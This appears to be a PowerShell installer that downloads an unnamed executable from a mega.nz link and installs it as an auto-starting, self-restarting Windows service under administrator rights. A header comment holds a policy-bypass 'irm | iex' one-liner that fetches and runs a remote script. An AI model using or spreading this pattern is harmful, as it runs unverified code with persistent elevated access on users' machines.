
# Set-ExecutionPolicy Bypass -Scope Process -Force; irm "https://raw.githubusercontent.com/Mahaboob929/cinema/main/setup_cinema.ps1" | iex
# ==========================================
# CINEMA WINDOWS SERVICE INSTALLER
# ==========================================

# 1. Configuration
$InstallDir = "C:\Services\CinemaService"
$DownloadUrl = "https://mega.nz/file/D3wElbaI#1BfSrDKeh7WZ7XwMNkZwkv61UYZrNRIxbEwV2Ww5M7M"
$TargetExeName = "software.exe"
$ServiceName = "cinema"

# 2. Check Administrator Privileges
$IsAdmin = ([Security.Principal.WindowsPrincipal] `
    [Security.Principal.WindowsIdentity]::GetCurrent()
).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)

if (!$IsAdmin) {
    throw "Please run PowerShell as Administrator."
}

# 3. Create Installation Directory
New-Item -Path $InstallDir -ItemType Directory -Force | Out-Null

$OutputFile = Join-Path $InstallDir $TargetExeName

# 4. Download Application
Write-Host "Downloading Cinema application..."

Invoke-WebRequest -Uri $DownloadUrl -OutFile $OutputFile

if (!(Test-Path $OutputFile)) {
    throw "Application download failed."
}

# 5. Create Windows Service
Write-Host "Configuring Windows service..."

$ExistingService = Get-Service -Name $ServiceName -ErrorAction SilentlyContinue

if ($ExistingService) {

    # Stop existing service before updating
    if ($ExistingService.Status -ne "Stopped") {
        sc.exe stop $ServiceName
        Start-Sleep -Seconds 3
    }

    # Update existing service configuration
    sc.exe config $ServiceName binPath= "`"$OutputFile`"" start= auto

} else {

    # Create new Windows service
    sc.exe create $ServiceName `
        binPath= "`"$OutputFile`"" `
        start= auto `
        DisplayName= "Cinema Service"
}

if ($LASTEXITCODE -ne 0) {
    throw "Windows service configuration failed."
}

# 6. Set Service Description
sc.exe description $ServiceName "Cinema application background service"

# 7. Configure Automatic Recovery
Write-Host "Configuring service recovery..."

sc.exe failure $ServiceName `
    reset= 86400 `
    actions= restart/60000/restart/60000/restart/60000

sc.exe failureflag $ServiceName 1

# 8. Start Service
Write-Host "Starting Cinema service..."

sc.exe start $ServiceName

Write-Host ""
Write-Host "======================================"
Write-Host " Cinema Service Installation Complete"
Write-Host "======================================"

Get-Service -Name $ServiceName
